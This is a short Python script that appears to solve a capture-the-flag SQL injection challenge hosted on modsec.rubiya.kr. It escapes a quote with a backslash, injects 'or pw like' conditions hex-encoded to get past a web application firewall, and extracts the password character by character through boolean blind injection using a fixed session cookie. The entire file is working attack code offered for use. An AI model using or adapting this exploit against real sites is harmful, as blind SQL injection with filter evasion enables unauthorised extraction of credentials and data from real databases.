import requests
import string
import html

url = "https://modsec.rubiya.kr/chall/godzilla_799f2ae774c76c0bfd8429b8d5692918.php"

def req(pw):
    res = requests.get(url, params={
        'id': '\\',
        'pw': pw
    }, cookies={'PHPSESSID': '63bga6m2e2u6lk6v5tijlodtg3'})

    return html.unescape(res.text)

def leak(payload):
    resp = req(f'or {payload} #')

    return resp.lower().count("admin") > 2

def obf(s):
    return f'0x{s.encode().hex()}'

charset = string.digits + string.ascii_lowercase
pw = ''

while True:
    for char in charset:
        print("Trying:", char, '|', pw)

        match = f"{pw}{char}%"

        if leak(f"pw like {obf(match)}"):
            pw += char
            break